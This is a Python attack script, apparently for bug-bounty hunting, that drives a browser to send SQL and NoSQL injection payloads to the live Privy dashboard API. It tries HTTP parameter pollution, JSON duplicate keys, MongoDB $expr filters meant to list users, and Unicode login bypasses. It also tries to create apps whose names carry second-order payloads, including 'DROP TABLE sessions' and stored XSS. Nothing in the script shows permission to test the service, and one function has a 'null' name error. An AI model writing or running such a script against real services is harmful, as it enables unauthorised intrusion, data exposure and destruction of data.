"""
🔥 PRIVY ELITE SQL/NoSQL INJECTION
Técnicas avanzadas cuando payloads básicos fallan
$10,000+ tier attacks
"""
# -*- coding: utf-8 -*-
import sys
import io
sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding='utf-8')

import time
import json
from datetime import datetime
import os
import subprocess
import urllib.parse

try:
    from DrissionPage import ChromiumPage, ChromiumOptions
except ImportError:
    print("ERROR: DrissionPage no instalado")
    sys.exit(1)

class EliteLogger:
    def __init__(self):
        self.log_file = 'privy_elite_attack.log'
        self.vulns_file = 'privy_elite_vulns.json'
        self.screenshot_dir = 'privy_elite_screens'
        self.vulnerabilities = []
        self.tests_run = 0
        self.screenshot_count = 0
        
        os.makedirs(self.screenshot_dir, exist_ok=True)
        open(self.log_file, 'w').close()
    
    def log(self, level, msg):
        timestamp = datetime.now().strftime('%H:%M:%S')
        line = f"[{timestamp}] [{level:8s}] {msg}"
        
        colors = {'TEST': '\033[96m', 'VULN': '\033[91m', 'SUCCESS': '\033[92m',
                 'WARNING': '\033[93m', 'INFO': '\033[0m'}
        
        print(f"{colors.get(level, '\033[0m')}{line}\033[0m")
        
        with open(self.log_file, 'a', encoding='utf-8') as f:
            f.write(line + '\n')
    
    def screenshot(self, page, desc):
        self.screenshot_count += 1
        filename = f"{self.screenshot_count:03d}_{desc}.png"
        filepath = os.path.join(self.screenshot_dir, filename)
        try:
            page.get_screenshot(path=filepath)
            self.log('INFO', f"📸 {filename}")
        except: pass
    
    def test(self, name):
        self.tests_run += 1
        self.log('INFO', "\n"+"="*70)
        self.log('TEST', f"[#{self.tests_run}] {name}")
        self.log('INFO', "="*70)
    
    def vuln(self, vtype, sev, detail, url='', payload=''):
        vuln = {
            'id': len(self.vulnerabilities) + 1, 'type': vtype, 'severity': sev,
            'detail': detail, 'url': url, 'payload': payload,
            'timestamp': datetime.now().isoformat()
        }
        self.vulnerabilities.append(vuln)
        
        emoji = {'CRITICAL': '🚨', 'HIGH': '⚠️', 'MEDIUM': '🔶'}
        self.log('VULN', f"{emoji.get(sev, '📌')} [{sev}] {vtype}")
        self.log('VULN', f"  → {detail}")
        
        with open(self.vulns_file, 'w') as f:
            json.dump(self.vulnerabilities, f, indent=2)
        return vuln
    
    def success(self, m): self.log('SUCCESS', f"✅ {m}")
    def info(self, m): self.log('INFO', m)
    def warn(self, m): self.log('WARNING', f"⚠️  {m}")

logger = EliteLogger()

def connect_brave():
    logger.info("="*70)
    logger.info("🔥 PRIVY ELITE INJECTION ATTACK")
    logger.info("="*70)
    logger.info("Técnicas: Elite $10k+ tier")
    logger.info("="*70)
    logger.info("")
    
    result = subprocess.run(['tasklist'], capture_output=True, text=True)
    if 'brave.exe' not in result.stdout:
        return None
    
    logger.success("Brave detectado")
    
    brave_path = r"C:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe"
    
    try:
        co = ChromiumOptions()
        co.set_browser_path(brave_path)
        page = ChromiumPage(addr_or_opts=co)
        
        logger.success("Conectado!")
        
        # Banner elite
        try:
            page.run_js('''
                (function() {
                    const old = document.getElementById('pentest-banner');
                    if (old) old.remove();
                    
                    const banner = document.createElement('div');
                    banner.id = 'pentest-banner';
                    banner.innerHTML = `
                        <div style="position:fixed;top:0;left:0;right:0;background:linear-gradient(90deg,#9900ff,#ff0066);color:white;padding:10px;text-align:center;font-weight:bold;z-index:999999;box-shadow:0 2px 10px rgba(0,0,0,0.5);">
                            🔥 ELITE MODE - ADVANCED TECHNIQUES 🔥
                        </div>
                    `;
                    document.body.insertBefore(banner, document.body.firstChild);
                    document.body.style.marginTop = '50px';
                })();
            ''')
            logger.success("Banner ELITE inyectado (morado)!")
        except:
            pass
        
        return page
    except Exception as e:
        return None

def test_hpp(page):
    """HTTP Parameter Pollution"""
    logger.test("HPP (HTTP Parameter Pollution)")
    
    try:
        logger.info("Técnica: WAF revisa primer param, backend usa último")
        logger.info("")
        
        # Navigate to apps API
        base = 'https://dashboard.privy.io/api/v1/apps'
        
        # HPP payloads
        payloads = [
            f"{base}?id=safe&id=' OR 1=1--",
            f"{base}?filter=normal&filter={urllib.parse.quote(json.dumps({'$ne': null}))}",
            f"{base}?sort=name&sort=name' OR SLEEP(3)--",
        ]
        
        for payload in payloads:
            logger.info(f"Payload: {payload[:80]}...")
            
            result = page.run_js(f'''
                (async () => {{
                    try {{
                        const start = Date.now();
                        const resp = await fetch('{payload}', {{credentials: 'include'}});
                        const elapsed = Date.now() - start;
                        
                        if (resp.status === 200) {{
                            const data = await resp.json();
                            return {{status: 200, hasData: data && data.length > 0, elapsed}};
                        }}
                        return {{status: resp.status, elapsed}};
                    }} catch(e) {{
                        return {{error: true}};
                    }}
                }})()
            ''')
            
            if result:
                if result.get('hasData'):
                    logger.vuln('HPP_INJECTION', 'HIGH',
                              'HTTP Parameter Pollution allows SQL/NoSQL injection',
                              payload[:100], payload[-50:])
                elif result.get('elapsed', 0) > 2500:
                    logger.vuln('HPP_BLIND_INJECTION', 'HIGH',
                              f"Blind injection via HPP - delay {result['elapsed']}ms",
                              payload[:100], payload[-50:])
            
            time.sleep(0.5)
        
    except Exception as e:
        logger.info(f"Error: {e}")

def test_json_duplicate_key(page):
    """JSON Duplicate Key Injection"""
    logger.test("JSON Duplicate Key Injection")
    
    try:
        logger.info("Técnica: WAF valida primera key, MongoDB usa última")
        logger.info("")
        
        # Test en login methods page
        logger.info("Testing en login configuration...")
        
        page.get('https://dashboard.privy.io/api/v1/auth/validate', timeout=10)
        time.sleep(1)
        
        payload = '{"email": "test@privy.io", "email": {"$ne": null}}'
        
        logger.info(f"Payload: {payload}")
        
        result = page.run_js(f'''
            (async () => {{
                try {{
                    const resp = await fetch('/api/v1/auth/validate', {{
                        method: 'POST',
                        headers: {{'Content-Type': 'application/json'}},
                        body: '{payload}',
                        credentials: 'include'
                    }});
                    
                    if (resp.status === 200) {{
                        const data = await resp.json();
                        return {{status: 200, data: JSON.stringify(data).substring(0, 100)}};
                    }}
                    return {{status: resp.status}};
                }} catch(e) {{
                    return {{error: e.toString()}};
                }}
            }})()
        ''')
        
        if result and result.get('status') == 200:
            logger.vuln('JSON_DUPLICATE_KEY', 'CRITICAL',
                      'Duplicate key bypass - MongoDB uses last occurrence',
                      '/api/v1/auth/validate', payload)
        
    except Exception as e:
        logger.info(f"Error: {e}")

def test_second_order(page):
    """Second-Order Injection ($10k tier)"""
    logger.test("Second-Order Injection")
    
    try:
        logger.info("Técnica: Inyectar payload que se ejecuta cuando admin ve logs")
        logger.info("")
        
        # Ir a crear/editar app
        page.get('https://dashboard.privy.io/apps', timeout=15)
        time.sleep(2)
        
        logger.screenshot(page, "apps_before_injection")
        
        # Payloads para nombre de app (second-order)
        second_order_payloads = [
            "Test App'; DROP TABLE sessions--",
            "App{{7*7}}",  # Template injection
            "App<script>alert(1)</script>",  # XSS second-order
            'App" OR "1"="1',
        ]
        
        logger.info("Intentando inyectar en campos que se procesan luego...")
        
        for payload in second_order_payloads:
            logger.info(f"\nPayload: {payload}")
            
            # Intentar crear app con nombre malicioso
            result = page.run_js(f'''
                (async () => {{
                    try {{
                        const resp = await fetch('/api/v1/apps', {{
                            method: 'POST',
                            headers: {{'Content-Type': 'application/json'}},
                            body: JSON.stringify({{
                                name: "{payload}",
                                description: "Test"
                            }}),
                            credentials: 'include'
                        }});
                        
                        return {{status: resp.status}};
                    }} catch(e) {{
                        return {{error: e.toString()}};
                    }}
                }})()
            ''')
            
            if result and result.get('status') == 201:
                logger.warn(f"App creada con payload malicioso!")
                logger.warn("POSIBLE SECOND-ORDER - Verificar si se ejecuta en dashboard/logs")
                logger.screenshot(page, f"second_order_{logger.screenshot_count}")
            
            time.sleep(0.5)
        
    except Exception as e:
        logger.info(f"Error: {e}")

def test_mongodb_expr(page):
    """MongoDB $expr operator (bypasses $where filters)"""
    logger.test("MongoDB $expr Operator Injection")
    
    try:
        logger.info("Técnica: $expr bypassed cuando solo filtran $where/$regex")
        logger.info("")
        
        payloads = [
            '{"$expr": {"$gt": ["$password", "$username"]}}',
            '{"$expr": {"$eq": [1, 1]}}',  # Always true
        ]
        
        for payload in payloads:
            logger.info(f"\nPayload: {payload}")
            
            result = page.run_js(f'''
                (async () => {{
                    try {{
                        const resp = await fetch('/api/v1/users?filter=' + encodeURIComponent('{payload}'), {{
                            credentials: 'include'
                        }});
                        
                        if (resp.status === 200) {{
                            const data = await resp.json();
                            return {{status: 200, hasData: Array.isArray(data) && data.length > 0}};
                        }}
                        return {{status: resp.status}};
                    }} catch(e) {{
                        return {{error: true}};
                    }}
                }})()
            ''')
            
            if result and result.get('hasData'):
                logger.vuln('MONGODB_EXPR_INJECTION', 'HIGH',
                          '$expr operator bypasses WAF filters',
                          '/api/v1/users', payload)
            
            time.sleep(0.5)
        
    except Exception as e:
        logger.info(f"Error: {e}")

def test_unicode_bypass(page):
    """Unicode/Homoglyph Attack"""
    logger.test("Unicode Bypass")
    
    try:
        logger.info("Técnica: Usar caracteres Unicode similares a ' or \"")
        logger.info("")
        
        # Unicode alternatives
        payloads = [
            "admin%ca%bc OR 1=1",  # U+CA00 Korean char similar to '
            "test\u2032 OR 1=1",   # U+2032 prime (looks like ')
        ]
        
        for payload in payloads:
            logger.info(f"\nPayload: {payload}")
            
            result = page.run_js(f'''
                (async () => {{
                    try {{
                        const resp = await fetch('/api/v1/auth/login', {{
                            method: 'POST',
                            headers: {{'Content-Type': 'application/json'}},
                            body: JSON.stringify({{username: "{payload}", password: "test"}}),
                            credentials: 'include'
                        }});
                        
                        return {{status: resp.status}};
                    }} catch(e) {{
                        return {{error: true}};
                    }}
                }})()
            ''')
            
            if result and result.get('status') == 200:
                logger.vuln('UNICODE_BYPASS', 'CRITICAL',
                          'Unicode characters bypass WAF sanitization',
                          '/api/v1/auth/login', payload)
            
            time.sleep(0.5)
        
    except Exception as e:
        logger.info(f"Error: {e}")

def report():
    logger.info("\n"+"="*70)
    logger.info("📊 REPORTE ELITE ATTACK")
    logger.info("="*70)
    logger.info("")
    
    logger.info(f"🧪 Tests: {logger.tests_run}")
    logger.info(f"📸 Screenshots: {logger.screenshot_count}")
    logger.info(f"🎯 Vulnerabilidades: {len(logger.vulnerabilities)}")
    logger.info("")
    
    if logger.vulnerabilities:
        logger.info("🚨 VULNERABILIDADES ELITE ENCONTRADAS:")
        
        by_sev = {'CRITICAL': [], 'HIGH': [], 'MEDIUM': []}
        for v in logger.vulnerabilities:
            by_sev[v['severity']].append(v)
        
        total = 0
        for sev in ['CRITICAL', 'HIGH', 'MEDIUM']:
            if by_sev[sev]:
                logger.info(f"\n  [{sev}]:")
                for v in by_sev[sev]:
                    logger.info(f"    #{v['id']}: {v['type']}")
                    logger.info(f"         {v['detail']}")
                
                vals = {'CRITICAL': 15000, 'HIGH': 5000, 'MEDIUM': 2000}
                total += len(by_sev[sev]) * vals[sev]
        
        logger.success(f"\n💰 VALOR ESTIMADO: ${total:,}")
        logger.info("")
        logger.success("🎯 SIGUIENTE: Crear PoC detallado y reportar!")
    else:
        logger.info("No se encontraron vulnerabilidades con técnicas elite")
        logger.info("Privy tiene seguridad de nivel enterprise")
    
    logger.info("")
    logger.success(f"💾 Logs: {logger.log_file}, {logger.screenshot_dir}/")

def main():
    try:
        page = connect_brave()
        if not page:
            return
        
        # Tests ELITE
        test_hpp(page)
        test_json_duplicate_key(page)
        test_second_order(page)
        test_mongodb_expr(page)
        test_unicode_bypass(page)
        
        report()
        
        logger.info("\n✅ Elite attack completado!")
        logger.info("Banner morado = Elite mode")
        
    except KeyboardInterrupt:
        logger.info("\n\n⚠️  Interrumpido")
        report()
    except Exception as e:
        logger.info(f"Error: {e}")

if __name__ == "__main__":
    main()
